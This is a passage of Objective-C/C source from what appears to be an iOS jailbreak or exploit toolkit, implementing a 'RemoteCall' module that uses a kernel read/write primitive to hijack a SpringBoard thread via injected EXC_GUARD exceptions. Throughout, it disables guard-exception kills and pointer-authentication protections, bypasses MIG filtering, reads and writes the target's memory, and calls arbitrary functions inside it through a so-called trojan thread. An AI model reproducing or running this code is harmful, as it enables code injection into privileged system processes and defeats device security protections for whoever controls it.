    }
    if (g_RC_dummyThread) pthread_cancel(g_RC_dummyThread);
    if (MACH_PORT_VALID(g_RC_dummyThreadMach)) {
        mach_port_deallocate(mach_task_self_, g_RC_dummyThreadMach);
    }
    clear_remote_shmem_cache();
    vm_clear_range_cache();
    (void)reap_dead_port_names("destroy_remote_call");
    g_RC_taskAddr = 0;
    g_RC_firstExceptionPort = MACH_PORT_NULL;
    g_RC_secondExceptionPort = MACH_PORT_NULL;
    g_RC_firstExceptionPortAddr = 0;
    g_RC_secondExceptionPortAddr = 0;
    g_RC_dummyThread = NULL;
    g_RC_dummyThreadMach = MACH_PORT_NULL;
    g_RC_dummyThreadAddr = 0;
    g_RC_dummyThreadTro = 0;
    g_RC_selfThreadAddr = 0;
    g_RC_selfThreadCtid = 0;
    g_RC_vmMap = 0;
    g_RC_callThreadAddr = 0;
    g_RC_trojanThreadAddr = 0;
    g_RC_pid = 0;
    g_RC_success = false;
    g_RC_creatingExtraThread = false;
    g_RC_borrowedCallThread = false;
    g_RC_borrowedCandOrigFlagsValid = false;
    g_RC_borrowedCandOrigFlagsThread = 0;
    g_RC_trojanOrigFlagsValid = false;
    g_RC_trojanOrigFlagsThread = 0;
    memset(&g_RC_callOriginalState, 0, sizeof(g_RC_callOriginalState));
    // The original thread is back, so nothing of ours is left in SpringBoard to
    // poison or to protect. This is also the teardown that releases any ports a
    // wedged abandon had to keep.
    g_RC_crossingPoisoned = false;
    g_RC_creatorParkAbortedUnchanged = false;
    g_RC_wedgeKeepPorts = false;
    g_RC_vphoneBridge = false;
    g_RC_trojanMem = 0;

    g_RC_threadList = [NSMutableArray new];
    pac_invalidate_thread_keys();

    return 0;
}

bool remote_call_has_local_state(void) {
    return g_RC_vphoneBridge ||
           g_RC_taskAddr ||
           MACH_PORT_VALID(g_RC_firstExceptionPort) ||
           MACH_PORT_VALID(g_RC_secondExceptionPort) ||
           g_RC_firstExceptionPortAddr ||
           g_RC_secondExceptionPortAddr ||
           g_RC_dummyThread ||
           MACH_PORT_VALID(g_RC_dummyThreadMach) ||
           g_RC_dummyThreadAddr ||
           g_RC_dummyThreadTro ||
           g_RC_vmMap ||
           g_RC_callThreadAddr ||
           g_RC_trojanThreadAddr ||
           g_RC_pid ||
           g_RC_trojanMem;
}

struct VMShmem *get_shmem_from_cache(uint64_t pageAddr)
{
    const int b = rc_shmem_bucket(pageAddr);
    for (int w = 0; w < 4; w++) {
        const uint16_t tag = g_RC_shmemIndex[b][w];
        if (tag == 0 || tag > SHMEM_CACHE_SIZE) continue;
        const int idx = (int)(tag - 1);
        if (g_RC_shmemCache[idx].used && g_RC_shmemCache[idx].remoteAddress == pageAddr) {
            g_RC_shmemUseCounter[idx] = ++g_RC_shmemClock;
            return &g_RC_shmemCache[idx];
        }
    }
    for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
        if (g_RC_shmemCache[i].used && g_RC_shmemCache[i].remoteAddress == pageAddr) {
            g_RC_shmemUseCounter[i] = ++g_RC_shmemClock;
            rc_shmem_index_insert(pageAddr, i);
            return &g_RC_shmemCache[i];
        }
    }
    return NULL;
}

struct VMShmem *put_shmem_in_cache(struct VMShmem *shmem)
{
    int slot = -1;
    for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
        if (!g_RC_shmemCache[i].used) { slot = i; break; }
    }
    if (slot < 0) {
        uint64_t oldest = UINT64_MAX;
        for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
            if (g_RC_shmemUseCounter[i] < oldest) {
                oldest = g_RC_shmemUseCounter[i];
                slot = i;
            }
        }
        if (slot < 0) {
            printf("[%s:%d] g_RC_shmemCache eviction failed\n", __FUNCTION__, __LINE__);
            return NULL;
        }
        release_shmem_slot(slot);
        uint64_t events = ++g_RC_shmemEvictions;
        if (events == 1 || (events % 256) == 0) {
            printf("[RemoteCall] shmem cache LRU evicted slot=%d events=%llu\n",
                   slot, (unsigned long long)events);
        }
    }
    g_RC_shmemCache[slot] = *shmem;
    g_RC_shmemCache[slot].used = true;
    g_RC_shmemUseCounter[slot] = ++g_RC_shmemClock;
    rc_shmem_index_insert(g_RC_shmemCache[slot].remoteAddress, slot);
    return &g_RC_shmemCache[slot];
}

struct VMShmem *get_shmem_for_page(uint64_t pageAddr)
{
    struct VMShmem *cached = get_shmem_from_cache(pageAddr);
    if (cached) return cached;

    struct VMShmem newShmem = vm_map_remote_page(g_RC_vmMap, pageAddr);
    if (!newShmem.localAddress) {
        static volatile uint64_t shmemRetryEvents = 0;
        uint64_t events = __sync_add_and_fetch(&shmemRetryEvents, 1);
        int usedSlots = 0;
        for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
            if (g_RC_shmemCache[i].used) usedSlots++;
        }
        if (usedSlots >= SHMEM_CACHE_SIZE - 16) {
            if (events == 1 || (events % 64) == 0) {
                printf("[RemoteCall] shmem map failed page=0x%llx (used=%d); trimming oldest slots event=%llu\n",
                       pageAddr, usedSlots, (unsigned long long)events);
            }
            release_oldest_shmem_slots(16);
        } else if (events == 1 || (events % 64) == 0) {
            printf("[RemoteCall] shmem map failed page=0x%llx (used=%d); reaping dead ports event=%llu\n",
                   pageAddr, usedSlots, (unsigned long long)events);
        }
        (void)reap_dead_port_names("shmem_retry");
        newShmem = vm_map_remote_page(g_RC_vmMap, pageAddr);
    }
    if (!newShmem.localAddress)
            return NULL;
    return put_shmem_in_cache(&newShmem);
}

bool remote_read(uint64_t src, void *dst, uint64_t size)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    bool res = remote_read_internal(src, dst, size);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

bool remote_read_internal(uint64_t src, void *dst, uint64_t size)
{
    if (g_RC_vphoneBridge)
        return rc_vphone_bridge_read(src, dst, size);

    if (!src || !dst || !size) return false;
    src = native_strip(src);
    uint64_t dstAddr = (uint64_t)(uintptr_t)dst;
    uint64_t until = src + size;

    while (src < until) {
        uint64_t remaining = until - src;
        uint64_t offs      = src & PAGE_MASK;
        uint64_t roundUp   = (src + PAGE_SIZE) & ~PAGE_MASK;
        uint64_t copyCount = (roundUp - src < remaining) ? (roundUp - src) : remaining;
        uint64_t pageAddr  = src & ~PAGE_MASK;

        struct VMShmem *page = get_shmem_for_page(pageAddr);
        if (!page) {
            NSLog(@"[RemoteCall] DIAG remote_read FAIL no page for src=0x%llx",
                  (unsigned long long)src);
            return false;
        }
        memcpy((void *)(uintptr_t)dstAddr, (void *)(uintptr_t)(page->localAddress + offs), (size_t)copyCount);
        src     += copyCount;
        dstAddr += copyCount;
    }
    return true;
}

uint64_t remote_read64(uint64_t src)
{
    uint64_t val = 0;
    if (!remote_read(src, &val, sizeof(val))) return 0;
    return val;
}

void remote_hexdump(uint64_t remoteAddr, size_t size)
{
    uint8_t *buf = (uint8_t *)malloc(size);
    if (!buf) {
        return;
    }

    if (!remote_read(remoteAddr, buf, size)) {
        printf("[%s:%d] remote_read failed at 0x%llx\n", __FUNCTION__, __LINE__, (unsigned long long)remoteAddr);
        free(buf);
        return;
    }

    char ascii[17];
    ascii[16] = '\0';
    for (size_t i = 0; i < size; ++i) {
        if ((i % 16) == 0)
            printf("[0x%016llx+0x%03zx] ", (unsigned long long)remoteAddr, i);

        printf("%02X ", buf[i]);
        ascii[i % 16] = (buf[i] >= ' ' && buf[i] <= '~') ? buf[i] : '.';

        if ((i + 1) % 8 == 0 || i + 1 == size) {
            printf(" ");
            if ((i + 1) % 16 == 0) {
                printf("|  %s \n", ascii);
            } else if (i + 1 == size) {
                ascii[(i + 1) % 16] = '\0';
                if ((i + 1) % 16 <= 8) printf(" ");
                for (size_t j = (i + 1) % 16; j < 16; ++j)
                    printf("   ");
                printf("|  %s \n", ascii);
            }
        }
    }

    free(buf);
}

bool remote_write(uint64_t dst, const void *src, uint64_t size)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    bool res = remote_write_internal(dst, src, size);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

bool remote_write_internal(uint64_t dst, const void *src, uint64_t size)
{
    if (g_RC_vphoneBridge)
        return rc_vphone_bridge_write(dst, src, size);

    if (!src || !dst || !size) return false;
    dst = native_strip(dst);

    uint64_t srcAddr = (uint64_t)(uintptr_t)src;
    uint64_t until   = dst + size;

    while (dst < until) {
        uint64_t remaining = until - dst;
        uint64_t offs      = dst & PAGE_MASK;
        uint64_t roundUp   = (dst + PAGE_SIZE) & ~PAGE_MASK;
        uint64_t copyCount = (roundUp - dst < remaining) ? (roundUp - dst) : remaining;
        uint64_t pageAddr  = dst & ~PAGE_MASK;

        struct VMShmem *page = get_shmem_for_page(pageAddr);
        if (!page) {
            printf("[%s:%d] remote_write failed: unable to find remote page\n", __FUNCTION__, __LINE__);
            return false;
        }

        memcpy((void *)(uintptr_t)(page->localAddress + offs), (const void *)(uintptr_t)srcAddr, (size_t)copyCount);
        dst     += copyCount;
        srcAddr += copyCount;
    }
    return true;
}

bool remote_write64(uint64_t dst, uint64_t val)
{
    return remote_write(dst, &val, sizeof(val));
}

bool remote_writeStr(uint64_t dst, const char *str)
{
    if (!str) return false;

    size_t len = strlen(str) + 1;
    return remote_write(dst, str, len);
}

uint64_t remote_call_trojan_mem(void)
{
    return g_RC_trojanMem;
}

uint64_t retry_first_thread(bool useMigFilterBypass) {
    if (useMigFilterBypass)
        mig_bypass_pause();

    sleep(1);

    if (useMigFilterBypass)
        mig_bypass_resume();

    return kread64(g_RC_taskAddr + off_task_threads_next);
}

static NSArray<NSNumber *> *collect_all_task_threads_checked(uint64_t taskAddr, bool *outCleanComplete) {
    if (outCleanComplete) *outCleanComplete = false;
    NSMutableArray<NSNumber *> *list = [NSMutableArray new];
    if (!taskAddr || !is_kaddr_valid(taskAddr)) return list;
    const uint64_t head = taskAddr + off_task_threads_next;
    uint64_t curr = kread64(head);
    int count = 0;
    while (curr && curr != head && curr != taskAddr && is_kaddr_valid(curr) && count < 512) {
        [list addObject:@(curr)];
        curr = kread64(curr + off_thread_task_threads_next);
        count++;
    }
    if (outCleanComplete && (curr == head || curr == taskAddr)) {
        *outCleanComplete = true;
    }
    return list;
}

static NSArray<NSNumber *> *collect_all_task_threads(uint64_t taskAddr) {
    return collect_all_task_threads_checked(taskAddr, NULL);
}

static uint64_t rc_temp_alloc_str_table(const char *const *strs, int count, uint64_t *outPtrs)
{
    if (!strs || count <= 0 || !outPtrs) return 0;
    uint8_t localBuf[256];
    size_t offs[16];
    if (count > 16) return 0;
    memset(localBuf, 0, sizeof(localBuf));
    size_t pos = 0;
    for (int i = 0; i < count; i++) {
        const char *s = strs[i] ?: "";
        size_t n = strlen(s) + 1;
        if (pos + n > sizeof(localBuf)) return 0;
        offs[i] = pos;
        memcpy(localBuf + pos, s, n);
        pos += n;
    }

    uint64_t remoteBuf = do_remote_call_temp(100, "malloc", sizeof(localBuf), 0,0,0,0,0,0,0);
    if (!g_RC_success || !remoteBuf) return 0;

    for (int attempt = 0; attempt < 3; attempt++) {
        clear_remote_shmem_cache();
        if (!remote_write(remoteBuf, localBuf, sizeof(localBuf))) continue;
        uint8_t verify[sizeof(localBuf)];
        if (!remote_read(remoteBuf, verify, sizeof(localBuf))) continue;
        if (memcmp(verify, localBuf, sizeof(localBuf)) != 0) continue;
        size_t lastLen = strlen(strs[count - 1] ?: "");
        uint64_t gotLen = do_remote_call_temp(100, "strlen", remoteBuf + offs[count - 1], 0,0,0,0,0,0,0);
        if (g_RC_success && gotLen == (uint64_t)lastLen) {
            for (int i = 0; i < count; i++) outPtrs[i] = remoteBuf + offs[i];
            return remoteBuf;
        }
    }
    do_remote_call_temp(100, "free", remoteBuf, 0,0,0,0,0,0,0);
    return 0;
}

static bool rc_try_spawn_nsthread_call_thread(uint64_t taskAddr,
                                             mach_port_t secondExceptionPort,
                                             mach_exception_code_t guardCode,
                                             bool useMigFilterBypass)
{
    static const char *const kNames[8] = {
        "NSLock",
        "NSThread",
        "alloc",
        "init",
        "lock",
        "unlock",
        "release",
        "detachNewThreadSelector:toTarget:withObject:"
    };
    uint64_t ptrs[8] = {0};
    uint64_t strBuf = rc_temp_alloc_str_table(kNames, 8, ptrs);
    if (!strBuf || !g_RC_success) {
        RC_DIAG("nsThread spawn: string table alloc failed");
        return false;
    }

    uint64_t clsNSLock   = do_remote_call_temp(100, "objc_getClass", ptrs[0], 0,0,0,0,0,0,0);
    uint64_t clsNSThread = g_RC_success ? do_remote_call_temp(100, "objc_getClass", ptrs[1], 0,0,0,0,0,0,0) : 0;
    uint64_t selAlloc    = g_RC_success ? do_remote_call_temp(100, "sel_registerName", ptrs[2], 0,0,0,0,0,0,0) : 0;
    uint64_t selInit     = g_RC_success ? do_remote_call_temp(100, "sel_registerName", ptrs[3], 0,0,0,0,0,0,0) : 0;
    uint64_t selLock     = g_RC_success ? do_remote_call_temp(100, "sel_registerName", ptrs[4], 0,0,0,0,0,0,0) : 0;
    uint64_t selUnlock   = g_RC_success ? do_remote_call_temp(100, "sel_registerName", ptrs[5], 0,0,0,0,0,0,0) : 0;
    uint64_t selRelease  = g_RC_success ? do_remote_call_temp(100, "sel_registerName", ptrs[6], 0,0,0,0,0,0,0) : 0;
    uint64_t selDetach   = g_RC_success ? do_remote_call_temp(100, "sel_registerName", ptrs[7], 0,0,0,0,0,0,0) : 0;

    if (!g_RC_success || clsNSLock < 0x100000000ULL || clsNSThread < 0x100000000ULL ||
        !selAlloc || !selInit || !selLock || !selUnlock || !selRelease || !selDetach) {
        RC_DIAG("nsThread spawn: symbol/selector resolve failed");
        do_remote_call_temp(100, "free", strBuf, 0,0,0,0,0,0,0);
        return false;
    }

    uint64_t lockAlloc = do_remote_call_temp(100, "objc_msgSend", clsNSLock, selAlloc, 0,0,0,0,0,0);
    uint64_t lockObj   = (g_RC_success && lockAlloc >= 0x100000000ULL)
                       ? do_remote_call_temp(100, "objc_msgSend", lockAlloc, selInit, 0,0,0,0,0,0) : 0;
    if (!g_RC_success || lockObj < 0x100000000ULL) {
        RC_DIAG("nsThread spawn: NSLock init failed");
        do_remote_call_temp(100, "free", strBuf, 0,0,0,0,0,0,0);
        return false;
    }

    do_remote_call_temp(100, "objc_msgSend", lockObj, selLock, 0,0,0,0,0,0);
    if (!g_RC_success) {
        do_remote_call_temp(100, "objc_msgSend", lockObj, selRelease, 0,0,0,0,0,0);
        do_remote_call_temp(100, "free", strBuf, 0,0,0,0,0,0,0);
        return false;
    }

    NSArray<NSNumber *> *threadsBefore = collect_all_task_threads(taskAddr);
    do_remote_call_temp(100, "objc_msgSend", clsNSThread, selDetach, selLock, lockObj, 0, 0,0,0);
    if (!g_RC_success) {
        RC_DIAG("nsThread spawn: detachNewThreadSelector failed");
        do_remote_call_temp(100, "objc_msgSend", lockObj, selUnlock, 0,0,0,0,0,0);
        do_remote_call_temp(100, "objc_msgSend", lockObj, selRelease, 0,0,0,0,0,0);
        do_remote_call_temp(100, "free", strBuf, 0,0,0,0,0,0,0);
        return false;
    }

    uint64_t newThreadAddr = 0;
    for (int poll = 0; poll < 15 && !newThreadAddr; poll++) {
        NSArray<NSNumber *> *threadsAfter = collect_all_task_threads(taskAddr);
        for (NSNumber *n in [threadsAfter reverseObjectEnumerator]) {
            if (![threadsBefore containsObject:n]) {
                uint64_t a = n.unsignedLongLongValue;
                if (is_kaddr_valid(a) && a != g_RC_trojanThreadAddr && thread_get_task(a) == taskAddr) {
                    newThreadAddr = a;
                    break;
                }
            }
        }
        if (!newThreadAddr) usleep(20000);
    }

    if (!newThreadAddr) {
        RC_DIAG("nsThread spawn: no new kernel thread detected (before=%lu)", (unsigned long)threadsBefore.count);
        do_remote_call_temp(100, "objc_msgSend", lockObj, selUnlock, 0,0,0,0,0,0);
        do_remote_call_temp(100, "objc_msgSend", lockObj, selRelease, 0,0,0,0,0,0);
        do_remote_call_temp(100, "free", strBuf, 0,0,0,0,0,0,0);
        return false;
    }

    // Give the detached NSThread a short window to settle inside [lockObj lock]
    // before arming secondExceptionPort + EXC_GUARD.
    usleep(20000);

    if (useMigFilterBypass) mig_bypass_resume();
    bool armed = rc_disable_user_jop(newThreadAddr) &&
                 set_exception_port_on_thread(secondExceptionPort, newThreadAddr, useMigFilterBypass) &&
                 inject_guard_exception(newThreadAddr, guardCode);
    if (useMigFilterBypass) mig_bypass_pause();

    if (!armed) {
        RC_DIAG("nsThread spawn: arm failed on thread=0x%llx", (unsigned long long)newThreadAddr);
        do_remote_call_temp(100, "objc_msgSend", lockObj, selUnlock, 0,0,0,0,0,0);
        do_remote_call_temp(100, "objc_msgSend", lockObj, selRelease, 0,0,0,0,0,0);
        do_remote_call_temp(100, "free", strBuf, 0,0,0,0,0,0,0);
        return false;
    }

    ExceptionMessage callExc = {0};
    bool caught = wait_exception(secondExceptionPort, &callExc, 80, false);
    do_remote_call_temp(100, "objc_msgSend", lockObj, selUnlock, 0,0,0,0,0,0);
    if (!caught) {
        caught = wait_exception(secondExceptionPort, &callExc, 1500, false);
    }

    clear_guard_exception(newThreadAddr);
    if (!caught || !exception_state_is_sane(&callExc)) {
        RC_DIAG("nsThread spawn: wait_exception %s on thread=0x%llx",
                caught ? "insane state" : "timeout", (unsigned long long)newThreadAddr);
        do_remote_call_temp(100, "objc_msgSend", lockObj, selRelease, 0,0,0,0,0,0);
        do_remote_call_temp(100, "free", strBuf, 0,0,0,0,0,0,0);
        return false;
    }

    g_RC_callThreadAddr = newThreadAddr;
    g_RC_borrowedCallThread = false;
    memset(&g_RC_callOriginalState, 0, sizeof(g_RC_callOriginalState));

    arm_thread_state64_internal park = callExc.threadState;
    sign_state(g_RC_trojanThreadAddr, &park, FAKE_PC_TROJAN, FAKE_LR_TROJAN);
    rc_prepare_exception_reply(newThreadAddr);
    reply_with_state(&callExc, &park);

    RC_DIAG("nsThread-park OK thread=0x%llx pc=0x%llx lr=0x%llx",
            (unsigned long long)newThreadAddr,
            (unsigned long long)park.__pc,
            (unsigned long long)park.__lr);

    do_remote_call_temp(100, "objc_msgSend", lockObj, selRelease, 0,0,0,0,0,0);
    do_remote_call_temp(100, "free", strBuf, 0,0,0,0,0,0,0);
    return true;
}

// NOTE: Do not run this function while "attaching xcode" on iOS 18+, it will make device unstable.
int init_remote_call(const char* process, bool useMigFilterBypass) {
    clear_remote_shmem_cache();
    vm_clear_range_cache();
    pac_invalidate_thread_keys();
    remote_call_note_init_failure(RemoteCallInitFailureNone, 0);
    g_RC_vphoneBridge = false;
    // crossingPoisoned clears here: a fresh trojan thread is a fresh subject, and
    // refusing to talk to it would leave the overlay permanently dead.
    //
    // wedgeKeepPorts does NOT clear here. This runs before any new thread exists, so
    // clearing it would disarm the catcher for a thread that is still parked on
    // 0x401 inside SpringBoard from the previous session -- which init then walks
    // past while scanning for a thread to hijack. Only destroy clears it, because
    // destroy is the path that actually kills or restores the thread. The cost of
    // holding it is two mach ports for the life of the process, which is nothing
    // next to a SpringBoard that cannot be brought back without a respawn.
    g_RC_crossingPoisoned = false;
    g_RC_creatorParkAbortedUnchanged = false;
    g_RC_trojanOrigFlagsValid = false;
    g_RC_trojanOrigFlagsThread = 0;
    g_RC_borrowedCandOrigFlagsValid = false;
    g_RC_borrowedCandOrigFlagsThread = 0;
    g_RC_bridgeDiag[0] = '\0';
    g_RC_failDiag[0] = '\0';

    if (cyanide_vphone_debug_build() &&
        process && strcmp(process, "SpringBoard") == 0) {
        if (rc_vphone_bridge_ping()) {
            g_RC_vphoneBridge = true;
            g_RC_success = true;
            g_RC_creatingExtraThread = true;
            g_RC_pid = (int)rc_vphone_bridge_call(2, 0, "getpid",
                                                  0, 0, 0, 0, 0, 0, 0, 0);
            if (g_RC_pid <= 0) g_RC_pid = 1;
            printf("[VPHONE-BRIDGE] using SpringBoard bridge pid=%d\n", g_RC_pid);
            return 0;
        }
        printf("[VPHONE-BRIDGE] SpringBoard bridge unavailable; falling back to KRW RemoteCall\n");
    }

    if (!g_kexploit_ready) {
        printf("[%s:%d] KRW unavailable; refusing RemoteCall init for %s\n",
               __FUNCTION__, __LINE__, process);
        remote_call_note_init_failure(RemoteCallInitFailureKRWUnavailable, 0);
        return -1;
    }

    if (terminus_is_active()) {
        if (terminus_tro_lock_return() == 0 ||
            terminus_tro_spill_from_fp() == 0 ||
            off_thread_t_tro == 0 ||
            off_thread_ast == 0 ||
            off_thread_ctid == 0 ||
            off_thread_mutex_lck_mtx_data == 0 ||
            off_task_task_exc_guard == 0 ||
            off_thread_machine_upcb == 0 ||
            off_thread_machine_contextdata == 0 ||
            off_thread_machine_kstackptr == 0 ||
            off_thread_options == 0 ||
            !terminus_thread_probe_verified() ||
            (!terminus_pac_verified() && off_thread_machine_flags == 0)) {
            printf("[%s:%d] Terminus runtime offsets incomplete; refusing RemoteCall init for %s\n",
                   __FUNCTION__, __LINE__, process);
            remote_call_note_init_failure(RemoteCallInitFailureKRWUnavailable, 0);
            return -1;
        }
    }

    uint64_t procAddr;
    if (g_RC_targetProcOverride) {
        procAddr = g_RC_targetProcOverride;
        g_RC_targetProcOverride = 0;
        printf("[%s:%d] using caller-supplied proc override for %s proc=%#llx\n",
               __FUNCTION__, __LINE__, process, procAddr);
    } else {
        procAddr = proc_find_by_name(process);
    }
    if (!procAddr || procAddr == (uint64_t)-1 || !is_kaddr_valid(procAddr + off_proc_p_pid)) {
        printf("[%s:%d] process not found or invalid: %s proc=%#llx\n",
               __FUNCTION__, __LINE__, process, procAddr);
        remote_call_note_init_failure(RemoteCallInitFailureProcessMissing, 0);
        return -1;
    }
    uint32_t targetPid = kread32(procAddr + off_proc_p_pid);
    printf("[RemoteCall] Found %s in kernel (pid=%u) — preparing EXC_GUARD thread hijack.\n", process, targetPid);
    RC_DEBUG("[%s:%d] process: %s, pid: %u\n", __FUNCTION__, __LINE__, process, targetPid);
    g_RC_taskAddr = proc_task(procAddr);
    if (!g_RC_taskAddr || !is_kaddr_valid(g_RC_taskAddr)) {
        printf("[%s:%d] invalid task for process %s proc=%#llx task=%#llx\n",
               __FUNCTION__, __LINE__, process, procAddr, g_RC_taskAddr);
        remote_call_note_init_failure(RemoteCallInitFailureInvalidTask, targetPid);
        return -1;
    }

    uint64_t selfTask = task_self();
    if (!selfTask || !is_kaddr_valid(selfTask)) {
        printf("[%s:%d] invalid self task while preparing %s RemoteCall task=%#llx\n",
               __FUNCTION__, __LINE__, process, selfTask);
        remote_call_note_init_failure(RemoteCallInitFailureInvalidTask, targetPid);
        return -1;
    }
    if (terminus_is_active()) {
        uint64_t selfPortTask = task_get_ipc_port_kobject(selfTask, mach_task_self_);
        if (terminus_canonicalize_ptr(selfPortTask) != terminus_canonicalize_ptr(selfTask)) {
            printf("[%s:%d] Terminus IPC verification failed selfTask=%#llx kobj=%#llx\n",
                   __FUNCTION__, __LINE__, selfTask, selfPortTask);
            remote_call_note_init_failure(RemoteCallInitFailureInvalidTask, targetPid);
            return -1;
        }
    }
    RC_DEBUG("[%s:%d] targetTask=%#llx selfTask=%#llx\n",
             __FUNCTION__, __LINE__, g_RC_taskAddr, selfTask);

    mach_port_t firstExceptionPort = create_exception_port();
    mach_port_t secondExceptionPort = create_exception_port();

    RC_DEBUG("[%s:%d] firstExceptionPort: 0x%x, secondExceptionPort: 0x%x\n", __FUNCTION__, __LINE__, firstExceptionPort, secondExceptionPort);

    if (!firstExceptionPort || !secondExceptionPort)
    {
        printf("[%s:%d] Couldn't create exception ports\n", __FUNCTION__, __LINE__);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureExceptionPort, targetPid);
        return -1;
    }

    // Make sure the task won't crash after we handle an exception.
    uint32_t preGuard = (off_task_task_exc_guard != 0) ? kread32(g_RC_taskAddr + off_task_task_exc_guard) : 0;
    if (disable_excguard_kill(g_RC_taskAddr) != 0) {
        printf("[%s:%d] failed to prepare task_exc_guard for %s task=%#llx\n",
               __FUNCTION__, __LINE__, process, g_RC_taskAddr);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureTaskGuard, targetPid);
        return -1;
    }
    uint32_t postGuard = (off_task_task_exc_guard != 0) ? kread32(g_RC_taskAddr + off_task_task_exc_guard) : 0;
    RC_DIAG("task_exc_guard 0x%x -> 0x%x", preGuard, postGuard);

    mach_exception_code_t guardCode = 0;
    EXC_GUARD_ENCODE_TYPE(guardCode, GUARD_TYPE_MACH_PORT);
    EXC_GUARD_ENCODE_FLAVOR(guardCode, kGUARD_EXC_INVALID_RIGHT);
    EXC_GUARD_ENCODE_TARGET(guardCode, 0xf503ULL);  // ??? what is 0xf503 value meaning?

    uint64_t firstPortAddr = task_get_ipc_port_kobject(selfTask, firstExceptionPort);
    uint64_t secondPortAddr = task_get_ipc_port_kobject(selfTask, secondExceptionPort);
    if (!firstPortAddr || !secondPortAddr)
        RC_DEBUG("[%s:%d] exception port kobjects first=%#llx second=%#llx (receive ports may have no kobject)\n",
                 __FUNCTION__, __LINE__, firstPortAddr, secondPortAddr);

    pthread_t dummyThread = NULL;
    void *dummyFunc = dlsym(RTLD_DEFAULT, "getpid");
    if (!dummyFunc) {
        printf("[%s:%d] dlsym(getpid) failed while preparing dummy thread\n",
               __FUNCTION__, __LINE__);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    RC_DEBUG("[%s:%d] creating local dummy thread for RemoteCall bootstrap\n",
             __FUNCTION__, __LINE__);
    int dummyErr = pthread_create_suspended_np(&dummyThread, NULL, (void *(*)(void *))dummyFunc, NULL);
    if (dummyErr != 0 || !dummyThread) {
        printf("[%s:%d] pthread_create_suspended_np(dummy) failed err=%d thread=%p\n",
               __FUNCTION__, __LINE__, dummyErr, dummyThread);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    mach_port_t dummyThreadMach = pthread_mach_thread_np(dummyThread);
    if (!dummyThreadMach) {
        printf("[%s:%d] pthread_mach_thread_np(dummy) returned null\n",
               __FUNCTION__, __LINE__);
        pthread_cancel(dummyThread);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    RC_DEBUG("[%s:%d] dummyThreadMach=0x%x\n",
             __FUNCTION__, __LINE__, dummyThreadMach);
    uint64_t dummyThreadAddr = task_get_ipc_port_kobject(selfTask, dummyThreadMach);
    if (!is_kaddr_valid(dummyThreadAddr)) {
        printf("[%s:%d] failed to resolve dummy thread kobject mach=0x%x addr=%#llx\n",
               __FUNCTION__, __LINE__, dummyThreadMach, dummyThreadAddr);
        pthread_cancel(dummyThread);
        mach_port_deallocate(mach_task_self_, dummyThreadMach);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    RC_DEBUG("[%s:%d] dummyThreadAddr=%#llx\n",
             __FUNCTION__, __LINE__, dummyThreadAddr);
    uint64_t dummyThreadTro = kread64(dummyThreadAddr + off_thread_t_tro);
    if (!is_kaddr_valid(dummyThreadTro)) {
        printf("[%s:%d] dummy thread tro invalid %#llx\n",
               __FUNCTION__, __LINE__, dummyThreadTro);
        pthread_cancel(dummyThread);
        mach_port_deallocate(mach_task_self_, dummyThreadMach);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    RC_DEBUG("[%s:%d] dummyThreadTro=%#llx\n",
             __FUNCTION__, __LINE__, dummyThreadTro);
    mach_port_t threadSelf = mach_thread_self();
    uint64_t selfThreadAddr = task_get_ipc_port_kobject(selfTask, threadSelf);
    if (!is_kaddr_valid(selfThreadAddr)) {
        printf("[%s:%d] failed to resolve self thread kobject mach=0x%x addr=%#llx\n",
               __FUNCTION__, __LINE__, threadSelf, selfThreadAddr);
        pthread_cancel(dummyThread);
        mach_port_deallocate(mach_task_self_, dummyThreadMach);
        mach_port_deallocate(mach_task_self_, threadSelf);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    uint32_t selfThreadCtid = kread32(selfThreadAddr + off_thread_ctid);
    RC_DEBUG("[%s:%d] selfThreadAddr=%#llx selfThreadCtid=%#x\n",
             __FUNCTION__, __LINE__, selfThreadAddr, selfThreadCtid);
    mach_port_deallocate(mach_task_self_, threadSelf);

    g_RC_creatingExtraThread = true;
    g_RC_firstExceptionPort = firstExceptionPort;
    g_RC_secondExceptionPort = secondExceptionPort;
    g_RC_firstExceptionPortAddr = firstPortAddr;
    g_RC_secondExceptionPortAddr = secondPortAddr;
    g_RC_dummyThread = dummyThread;
    g_RC_dummyThreadMach = dummyThreadMach;
    g_RC_dummyThreadAddr = dummyThreadAddr;
    g_RC_dummyThreadTro = dummyThreadTro;
    g_RC_selfThreadAddr = selfThreadAddr;
    g_RC_selfThreadCtid = selfThreadCtid;

    g_RC_threadList = [NSMutableArray new];

    int targetInjectedThreadCount = 2;
    RC_DEBUG("[%s:%d] Target injected threads: %d\n",
             __FUNCTION__, __LINE__, targetInjectedThreadCount);

    int retryCount = 0;
    int validThreadCount = 0;
    int successThreadCount = 0;
    uint64_t firstThread = kread64(g_RC_taskAddr + off_task_threads_next);
